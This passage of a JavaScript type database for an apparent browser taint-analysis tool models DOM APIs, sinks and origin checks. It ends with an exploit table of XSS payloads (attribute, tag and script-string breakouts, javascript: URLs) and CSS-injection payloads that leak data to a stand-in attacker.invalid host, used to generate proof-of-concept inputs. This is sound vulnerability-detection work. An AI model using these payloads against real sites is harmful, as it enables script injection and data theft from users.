        length:     { readType: 'Number' },
      },
    },
    Uint8Array:        { extends: 'TypedArray' },
    Int8Array:         { extends: 'TypedArray' },
    Uint8ClampedArray: { extends: 'TypedArray' },
    Int16Array:        { extends: 'TypedArray' },
    Uint16Array:       { extends: 'TypedArray' },
    Int32Array:        { extends: 'TypedArray' },
    Uint32Array:       { extends: 'TypedArray' },
    Float16Array:      { extends: 'TypedArray' },
    Float32Array:      { extends: 'TypedArray' },
    Float64Array:      { extends: 'TypedArray' },
    BigInt64Array:     { extends: 'TypedArray' },
    BigUint64Array:    { extends: 'TypedArray' },
    TrustedTypePolicyFactory: {
      props: {
        emptyHTML:     { readType: 'TrustedHTML' },
        emptyScript:   { readType: 'TrustedScript' },
        defaultPolicy: { readType: 'TrustedTypePolicy' },
      },
      methods: {
        createPolicy: { args: [{}, {}], returnType: 'TrustedTypePolicy', effect: { kind: 'trusted-types-policy', nameArg: 0 } },
        isHTML:       { args: [{}], returnType: 'Boolean' },
        isScript:     { args: [{}], returnType: 'Boolean' },
        isScriptURL:  { args: [{}], returnType: 'Boolean' },
      },
    },
    TrustedTypePolicy: {
      props: {
        name: { readType: 'String' },
      },
      methods: {
        createHTML:      { args: [{}], returnType: 'TrustedHTML',      preservesLabelsFromArg: 0 },
        createScript:    { args: [{}], returnType: 'TrustedScript',    preservesLabelsFromArg: 0 },
        createScriptURL: { args: [{}], returnType: 'TrustedScriptURL', preservesLabelsFromArg: 0 },
      },
    },
    TrustedHTML: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
    },
    TrustedScript: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
    },
    TrustedScriptURL: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
    },
    SVGUseElement: {
      extends: 'Element',
      props: {
        href: { readType: 'String' },
      },
    },
    GlobalWebAssemblyModuleCtor: {
      construct: { returnType: 'Object', effect: { kind: 'wasm-compile' } },
    },
    GlobalWebAssembly: {
      props: {
        Module: { readType: 'GlobalWebAssemblyModuleCtor' },
      },
      methods: {
        compile:              { returnType: 'Promise', effect: { kind: 'wasm-compile' } },
        compileStreaming:     { returnType: 'Promise', effect: { kind: 'wasm-compile' } },
        instantiate:          { returnType: 'Promise', effect: { kind: 'wasm-compile' } },
        instantiateStreaming: { returnType: 'Promise', effect: { kind: 'wasm-compile' } },
      },
    },
  },

  // Root name → type. Applied when the name is not shadowed by an
  // in-scope user declaration.
  roots: {
    location:       'Location',
    window:         'Window',
    document:       'Document',
    navigator:      'Navigator',
    history:        'History',
    navigation:     'Navigation',
    trustedTypes:   'TrustedTypePolicyFactory',
    localStorage:   'Storage',
    sessionStorage: 'SessionStorage',
    top:            'Window',
    parent:         'Window',
    opener:         'Window',
    self:           'Window',
    frames:         'Window',
    globalThis:     'Window',

    // Global callables modeled as singletons
    eval:        'GlobalEval',
    Function:    'GlobalFunctionCtor',
    setTimeout:  'GlobalSetTimeout',
    setInterval: 'GlobalSetInterval',
    importScripts: 'GlobalImportScripts',
    import:        'GlobalImport',
    fetch:          'GlobalFetch',
    queueMicrotask: 'GlobalQueueMicrotask',
    Request:        'GlobalRequestCtor',
    Response:       'GlobalResponseCtor',
    ReadableStream: 'GlobalReadableStreamCtor',
    WritableStream: 'GlobalWritableStreamCtor',
    TransformStream:'GlobalTransformStreamCtor',
    AbortController:'GlobalAbortControllerCtor',
    AbortSignal:    'GlobalAbortSignalCtor',
    Image:          'GlobalImageCtor',
    Audio:          'GlobalAudioCtor',
    FontFace:       'GlobalFontFaceCtor',
    Blob:           'GlobalBlobCtor',
    File:           'GlobalFileCtor',
    Document:          'GlobalDocumentCtor',
    EventTarget:       'GlobalEventTargetCtor',
    Window:            'GlobalWindowCtor',
    DocumentFragment:  'GlobalDocumentFragmentCtor',
    Node:              'GlobalNodeCtor',
    Element:           'GlobalElementCtor',
    HTMLElement:       'GlobalHTMLElementCtor',
    HTMLIFrameElement: 'GlobalHTMLIFrameElementCtor',
    HTMLCanvasElement: 'GlobalHTMLCanvasElementCtor',
    HTMLScriptElement: 'GlobalHTMLScriptElementCtor',
    HTMLAnchorElement: 'GlobalHTMLAnchorElementCtor',
    HTMLImageElement:  'GlobalHTMLImageElementCtor',
    XMLHttpRequest: 'GlobalXMLHttpRequestCtor',
    FileReader:     'GlobalFileReaderCtor',
    WebSocket:      'GlobalWebSocketCtor',
    EventSource:    'GlobalEventSourceCtor',
    WebTransport:   'GlobalWebTransportCtor',
    DOMParser:      'GlobalDOMParserCtor',
    CSSStyleSheet:  'GlobalCSSStyleSheetCtor',
    CSS:            'GlobalCSS',
    WebAssembly:    'GlobalWebAssembly',
    AudioContext:   'GlobalAudioContextCtor',
    URL:              'GlobalURLCtor',
    URLSearchParams:  'GlobalURLSearchParamsCtor',
    URLPattern:       'GlobalURLPatternCtor',
    cookieStore:      'CookieStore',
    FormData:         'GlobalFormDataCtor',
    Headers:          'GlobalHeadersCtor',
    BroadcastChannel: 'GlobalBroadcastChannelCtor',
    MessageChannel:   'GlobalMessageChannelCtor',
    Worker:            'GlobalWorkerCtor',
    SharedWorker:      'GlobalSharedWorkerCtor',
    TextEncoder:       'GlobalTextEncoderCtor',
    TextDecoder:       'GlobalTextDecoderCtor',
    TextEncoderStream:   'GlobalTextEncoderStreamCtor',
    TextDecoderStream:   'GlobalTextDecoderStreamCtor',
    CompressionStream:   'GlobalCompressionStreamCtor',
    DecompressionStream: 'GlobalDecompressionStreamCtor',
    caches:         'CacheStorage',
    decodeURIComponent: 'GlobalDecodeURIComponent',
    decodeURI:          'GlobalDecodeURI',
    atob:               'GlobalAtob',
    encodeURIComponent: 'GlobalEncodeURIComponent',
    encodeURI:          'GlobalEncodeURI',
    escape:             'GlobalEscape',
    btoa:               'GlobalBtoa',
    parseInt:           'GlobalParseInt',
    parseFloat:         'GlobalParseFloat',
    isNaN:              'GlobalIsNaN',
    isFinite:           'GlobalIsFinite',
    BigInt:             'GlobalBigInt',
    Number:             'GlobalNumber',
    Boolean:            'GlobalBoolean',
    Math:               'GlobalMath',
    Object:             'GlobalObjectCtor',
    Array:              'GlobalArrayCtor',
    String:             'GlobalStringCtor',
    JSON:               'GlobalJSON',
    Intl:               'GlobalIntl',
    Promise:            'GlobalPromiseCtor',
    RegExp:             'GlobalRegExpCtor',
    Date:               'GlobalDateCtor',
    Error:              'GlobalErrorCtor',
    TypeError:          'GlobalTypeErrorCtor',
    RangeError:         'GlobalRangeErrorCtor',
    SyntaxError:        'GlobalSyntaxErrorCtor',
    ReferenceError:     'GlobalReferenceErrorCtor',
    URIError:           'GlobalURIErrorCtor',
    EvalError:          'GlobalEvalErrorCtor',
    AggregateError:     'GlobalAggregateErrorCtor',
    Map:                'GlobalMapCtor',
    Set:                'GlobalSetCtor',
    WeakMap:            'GlobalWeakMapCtor',
    WeakSet:            'GlobalWeakSetCtor',
    WeakRef:            'GlobalWeakRefCtor',
    FinalizationRegistry: 'GlobalFinalizationRegistryCtor',
    Proxy:              'GlobalProxyCtor',
    Reflect:            'GlobalReflect',
    Atomics:            'GlobalAtomics',
    Iterator:           'GlobalIteratorCtor',
    Symbol:             'GlobalSymbolCtor',
    Event:              'GlobalEventCtor',
    CustomEvent:        'GlobalCustomEventCtor',
    ArrayBuffer:        'GlobalArrayBufferCtor',
    SharedArrayBuffer:  'GlobalSharedArrayBufferCtor',
    DataView:           'GlobalDataViewCtor',
    Uint8Array:         'GlobalUint8ArrayCtor',
    Int8Array:          'GlobalInt8ArrayCtor',
    Uint8ClampedArray:  'GlobalUint8ClampedArrayCtor',
    Int16Array:         'GlobalInt16ArrayCtor',
    Uint16Array:        'GlobalUint16ArrayCtor',
    Int32Array:         'GlobalInt32ArrayCtor',
    Uint32Array:        'GlobalUint32ArrayCtor',
    Float16Array:       'GlobalFloat16ArrayCtor',
    Float32Array:       'GlobalFloat32ArrayCtor',
    Float64Array:       'GlobalFloat64ArrayCtor',
    BigInt64Array:      'GlobalBigInt64ArrayCtor',
    BigUint64Array:     'GlobalBigUint64ArrayCtor',
    console:            'Console',
  },

  // createElement(tag) and similar → specific HTMLxElement type.
  tagMap: {
    iframe: 'HTMLIFrameElement',
    script: 'HTMLScriptElement',
    embed:  'HTMLEmbedElement',
    object: 'HTMLObjectElement',
    frame:  'HTMLFrameElement',
    a:      'HTMLAnchorElement',
    area:   'HTMLAreaElement',
    base:   'HTMLBaseElement',
    link:   'HTMLLinkElement',
    meta:   'HTMLMetaElement',
    form:   'HTMLFormElement',
    input:  'HTMLInputElement',
    button: 'HTMLButtonElement',
    style:  'HTMLStyleElement',
    img:    'HTMLImageElement',
    video:  'HTMLVideoElement',
    audio:  'HTMLAudioElement',
    source: 'HTMLSourceElement',
    track:    'HTMLTrackElement',
    template: 'HTMLTemplateElement',
    canvas:   'HTMLCanvasElement',
  },

  // Sources an unknown callee may have rewritten: after a call whose
  // target the engine cannot resolve, a read of these is not assumed to
  // equal an earlier read in the same job. (`location.*` only changes
  // through the TypeDB-declared mutators or a navigation.)
  sourceInvalidation: {
    byOpaqueCall: ['storage', 'cookie', 'window.name'],
  },

  // Cross-document message origin checks. `label` is the taint label of
  // message data; `originDelivery` is the delivery code of the property
  // holding the sender's origin; `selfOrigin` lists the reads that
  // denote the page's own origin. The engine drops a flow of message
  // data only when the path condition proves the sender origin EQUAL to
  // the page's own origin.
  //
  // `trustConcreteOrigins`: also accept equality with a concrete origin
  // literal or membership in a concrete allowlist of origins. Off by
  // default: a message from a named third-party origin is still input
  // from another party, so the flow is reported with the origin
  // constraint in its path condition (the PoC consumer then states which
  // origin the exploit page must be served from). A deployment that
  // treats its allowlisted origins as trusted turns this on.
  originChecks: {
    label: 'postMessage',
    originDelivery: 'postMessage:origin',
    trustConcreteOrigins: false,
    selfOrigin: [
      { type: 'Location', prop: 'origin' },
      { type: 'Window', prop: 'origin' },
    ],
  },

  // What an `html`-class write means for elements whose content is not
  // parsed as markup: `script.innerHTML = s` sets the script text,
  // `style.innerHTML = s` the style sheet text. Maps the element type
  // to the fact class a value needs to be inert there.
  rawTextElementSinks: {
    HTMLScriptElement: 'code',
    HTMLStyleElement: 'css',
  },

  // Attribute-name sinks: writing these attributes (via
  // `setAttribute(attr, v)` OR a direct attribute-write path)
  // classifies the value under the named sink kind regardless
  // of the concrete element type.
  attrSinks: {
    onclick: 'code', onload: 'code', onerror: 'code',
    onmouseover: 'code', onfocus: 'code', onblur: 'code',
    onsubmit: 'code', onchange: 'code', oninput: 'code',
    onkeydown: 'code', onkeyup: 'code', onkeypress: 'code',
    onmousedown: 'code', onmouseup: 'code', onmousemove: 'code',
    ondblclick: 'code', oncontextmenu: 'code', ondrag: 'code',
    ondrop: 'code', onscroll: 'code', onwheel: 'code',
    ontouchstart: 'code', ontouchend: 'code', ontouchmove: 'code',
    onanimationend: 'code', ontransitionend: 'code',
    src: 'url', href: 'url', srcdoc: 'html',
    action: 'url', formaction: 'url', data: 'url',
    'xlink:href': 'url',
    style: 'css',
  },

  // addEventListener(eventName, fn) → the fn's first param gets this type.
  eventMap: {
    message:      'MessageEvent',
    messageerror: 'MessageEvent',
    hashchange:   'HashChangeEvent',
    popstate:     'PopStateEvent',
    error:        'ErrorEvent',
    storage:      'StorageEvent',
    drop:         'DragEvent',
    dragover:     'DragEvent',
    dragenter:    'DragEvent',
    dragleave:    'DragEvent',
    dragstart:    'DragEvent',
    dragend:      'DragEvent',
    paste:        'ClipboardEvent',
    copy:         'ClipboardEvent',
    cut:          'ClipboardEvent',
    load:         'ProgressEvent',
    loadend:      'ProgressEvent',
    loadstart:    'ProgressEvent',
    progress:     'ProgressEvent',
  },

  // Exploit shape library, keyed by the `exploit` name declared
  // on sink descriptors. Each entry carries an ordered list of
  // `attempts`; a taint-report consumer walks the list building
  // an SMT predicate per attempt and asks Z3 to solve each
  // against the flow's pathFormula ∧ valueFormula. First SAT
  // wins, and the attempt's `payload` is the VALUE that arrives
  // at the sink when the model is realised.
  //
  //   trigger — the SMT predicate shape applied to the flow's
  //             valueFormula. 'contains' / 'equals' / 'prefixof'.
  //   payload — the string that must appear at the sink.
  //
  // Users who want to swap exploit shapes (custom sandbox, new
  // canary, etc.) replace this table via `options.typeDB` —
  // no code change needed.
  exploits: {
    // innerHTML / outerHTML / insertAdjacentHTML: HTML5 parsing
    // deliberately refuses to execute <script> tags injected
    // through these APIs. Attempts use shapes that DO execute:
    // event handlers on image / svg / iframe elements.
    'html-innerHTML': {
      attempts: [
        { name: 'img-onerror',    trigger: 'contains', payload: '<img src=x onerror=alert(1)>' },
        { name: 'svg-onload',     trigger: 'contains', payload: '<svg onload=alert(1)>' },
        { name: 'iframe-srcdoc',  trigger: 'contains', payload: '<iframe srcdoc="<img src=x onerror=alert(1)>"></iframe>' },
        { name: 'attr-breakout',  trigger: 'contains', payload: '" onerror="alert(1)' },
        // Context breakouts. Every candidate is concretely verified by the
        // HTML execution oracle (consumers/poc-oracle.js), so a payload that
        // lands inside an attribute value / raw-text element / comment where
        // it is inert is rejected and the next shape is tried.
        { name: 'attr-close-tag',      trigger: 'contains', payload: '"><img src=x onerror=alert(1)>' },
        { name: 'attr-autofocus',      trigger: 'contains', payload: '" autofocus tabindex=1 onfocus="alert(1)' },
        { name: 'attr-sq-close-tag',   trigger: 'contains', payload: '\'><img src=x onerror=alert(1)>' },
        { name: 'attr-sq-autofocus',   trigger: 'contains', payload: '\' autofocus tabindex=1 onfocus=\'alert(1)' },
        { name: 'attr-unquoted-autofocus', trigger: 'contains', payload: 'x autofocus tabindex=1 onfocus=alert(1) ' },
        { name: 'textarea-breakout',   trigger: 'contains', payload: '</textarea><img src=x onerror=alert(1)>' },
        { name: 'title-breakout',      trigger: 'contains', payload: '</title><img src=x onerror=alert(1)>' },
        { name: 'style-breakout',      trigger: 'contains', payload: '</style><img src=x onerror=alert(1)>' },
        { name: 'noscript-breakout',   trigger: 'contains', payload: '</noscript><img src=x onerror=alert(1)>' },
        { name: 'iframe-breakout',     trigger: 'contains', payload: '</iframe><img src=x onerror=alert(1)>' },
        { name: 'comment-breakout',    trigger: 'contains', payload: '--><img src=x onerror=alert(1)>' },
        { name: 'iframe-js-url',       trigger: 'contains', payload: 'javascript:alert(1)' },
        { name: 'html-squote-arith',   trigger: 'contains', payload: "'-alert(1)-'" },
      ],
    },
    // document.write / writeln: streaming parser; <script> DOES
    // execute. Script tag is the cleanest reproducer.
    'html-document-write': {
      attempts: [
        { name: 'script-tag',  trigger: 'contains', payload: '<script>alert(1)</script>' },
        { name: 'img-onerror', trigger: 'contains', payload: '<img src=x onerror=alert(1)>' },
        { name: 'attr-close-tag',    trigger: 'contains', payload: '"><img src=x onerror=alert(1)>' },
        { name: 'attr-autofocus',    trigger: 'contains', payload: '" autofocus tabindex=1 onfocus="alert(1)' },
        { name: 'attr-sq-close-tag', trigger: 'contains', payload: '\'><img src=x onerror=alert(1)>' },
        { name: 'attr-sq-autofocus', trigger: 'contains', payload: '\' autofocus tabindex=1 onfocus=\'alert(1)' },
        { name: 'attr-unquoted-autofocus', trigger: 'contains', payload: 'x autofocus tabindex=1 onfocus=alert(1) ' },
        { name: 'textarea-breakout', trigger: 'contains', payload: '</textarea><script>alert(1)</script>' },
        { name: 'title-breakout',    trigger: 'contains', payload: '</title><script>alert(1)</script>' },
        { name: 'style-breakout',    trigger: 'contains', payload: '</style><script>alert(1)</script>' },
        { name: 'script-breakout',   trigger: 'contains', payload: '</script><script>alert(1)</script>' },
        { name: 'comment-breakout',  trigger: 'contains', payload: '--><script>alert(1)</script>' },
        { name: 'iframe-js-url',     trigger: 'contains', payload: 'javascript:alert(1)' },
        { name: 'html-squote-arith', trigger: 'contains', payload: "'-alert(1)-'" },
      ],
    },
    // Active SVG / XML documents (`image/svg+xml`, `application/xhtml+xml`,
    // `text/xml`, `application/xml` Blobs). Must be well-formed XML so the
    // XML parser executes the handler/script rather than aborting.
    'svg-xml': {
      attempts: [
        { name: 'svg-onload-xml', trigger: 'contains', payload: '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>' },
        { name: 'svg-script-xml', trigger: 'contains', payload: '<script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>' },
        { name: 'script-tag',     trigger: 'contains', payload: '<script>alert(1)</script>' },
      ],
    },
    // URL-valued sinks (location.href, iframe.src, anchor.href,
    // window.open, etc.). Browser executes only when the value
    // STARTS with `javascript:` — so 'equals' is the tightest
    // constraint. 'data:text/html,...' is a fallback for frames
    // that disallow javascript:.
    'url-javascript-scheme': {
      attempts: [
        { name: 'javascript-url',           trigger: 'equals',         payload: 'javascript:alert(1)' },
        { name: 'javascript-url-comment',   trigger: 'prefixof',       payload: 'javascript:alert(1)//' },
        { name: 'javascript-url-authority', trigger: 'jsUrlAuthority', payload: 'javascript://example.com/%0aalert(1)' },
        { name: 'data-html',                trigger: 'equals',         payload: 'data:text/html,<script>alert(1)</script>' },
      ],
    },
    // script.src loads external JavaScript. The value must be
    // a URL serving a script with the desired side effect. For
    // a PoC we point at a data: URL whose body is the payload.
    'url-script': {
      attempts: [
        { name: 'data-script', trigger: 'equals', payload: 'data:text/javascript,alert(1)' },
      ],
    },
    // eval / new Function / setTimeout(string). Value must be
    // valid JS. Context-specific breakouts handle embedded string
    // literals, template literals, call arguments, comments, and
    // incomplete backslash-quote escapers; the JS context oracle
    // in consumers/poc-oracle.js prioritizes matching shapes and
    // verifies the synthesized code parses and calls alert(1).
    'js-expression': {
      attempts: [
        { name: 'alert-canary',           trigger: 'equals',   payload: 'alert(1)' },
        { name: 'arg-alert',              trigger: 'contains', payload: 'alert(1)' },
        { name: 'embedded-semi',          trigger: 'contains', payload: ';alert(1);' },
        { name: 'dquote-breakout',        trigger: 'contains', payload: '";alert(1);//' },
        { name: 'squote-breakout',        trigger: 'contains', payload: "';alert(1);//" },
        { name: 'squote-arith-breakout',  trigger: 'contains', payload: "'-alert(1)-'" },
        { name: 'dquote-arith-breakout',  trigger: 'contains', payload: '"-alert(1)-"' },
        { name: 'dquote-call-breakout',   trigger: 'contains', payload: '");alert(1);//' },
        { name: 'squote-call-breakout',   trigger: 'contains', payload: "');alert(1);//" },
        { name: 'tpl-interp-breakout',    trigger: 'contains', payload: '${alert(1)}' },
        { name: 'tpl-close-breakout',     trigger: 'contains', payload: '`;alert(1);//' },
        { name: 'paren-breakout',         trigger: 'contains', payload: ');alert(1);//' },
        { name: 'dquote-bs-bypass',       trigger: 'contains', payload: '\\\\";alert(1);//' },
        { name: 'squote-bs-bypass',       trigger: 'contains', payload: "\\\\';alert(1);//" },
        { name: 'dquote-call-bs-bypass',  trigger: 'contains', payload: '\\\\");alert(1);//' },
        { name: 'squote-call-bs-bypass',  trigger: 'contains', payload: "\\\\');alert(1);//" },
        { name: 'comment-line-breakout',  trigger: 'contains', payload: '\nalert(1)//' },
        { name: 'comment-block-breakout', trigger: 'contains', payload: '*/;alert(1);//' },
      ],
    },
    // CSS injection (`style.textContent`, `el.style.cssText`,
    // `el.style.setProperty`): exfiltration / UI redressing via
    // injected url() rule.
    'css-injection': {
      attempts: [
        { name: 'css-url-exfil', trigger: 'contains', payload: 'body{background:url(https://attacker.invalid/leak)}' },
        { name: 'css-import',    trigger: 'contains', payload: '@import url(https://attacker.invalid/x.css);' },
      ],
    },
    // `<meta http-equiv="refresh" content="...">` redirect / script URI.
    'meta-refresh': {
      attempts: [
        { name: 'meta-refresh-url', trigger: 'contains', payload: '0;url=javascript:alert(1)' },
      ],
    },
  },
};

// Wire createElement / createElementNS dynamic return-type maps
// from tagMap so they stay in sync. Kept here (not inline in the
// Document descriptor above) so tagMap remains the single source of
// truth.
(function () {
  var map = DEFAULT_TYPE_DB.types.Document.methods.createElement.returnType.map;
  var nsMap = DEFAULT_TYPE_DB.types.Document.methods.createElementNS.returnType.map;
  for (var tag in DEFAULT_TYPE_DB.tagMap) {
    map[tag] = DEFAULT_TYPE_DB.tagMap[tag];
    nsMap[tag] = DEFAULT_TYPE_DB.tagMap[tag];
  }
  nsMap.use = 'SVGUseElement';
  // Wire Element.setAttribute's sinkIfArgEquals.values to
  // db.attrSinks so attribute classification has exactly one
  // source of truth — the values object — shared by both the
  // call-site sinkIfArgEquals evaluator AND the direct
  // setAttribute(attr, v) sink checker.
  DEFAULT_TYPE_DB.types.Element.methods.setAttribute.args[0].sinkIfArgEquals.values = DEFAULT_TYPE_DB.attrSinks;
  DEFAULT_TYPE_DB.types.Element.methods.setAttributeNS.args[1].sinkIfArgEquals.values = DEFAULT_TYPE_DB.attrSinks;
})();

// Complete the default TypeDB with the ECMAScript built-in member catalogue
// (additive and idempotent; hand-written entries win), then deep-freeze it so
// no caller can silently corrupt shared engine state across `analyze()` runs.
require('./typedb-es-builtins.js').install(DEFAULT_TYPE_DB);
require('./typedb.js').deepFreezeTypeDB(DEFAULT_TYPE_DB);

module.exports = DEFAULT_TYPE_DB;
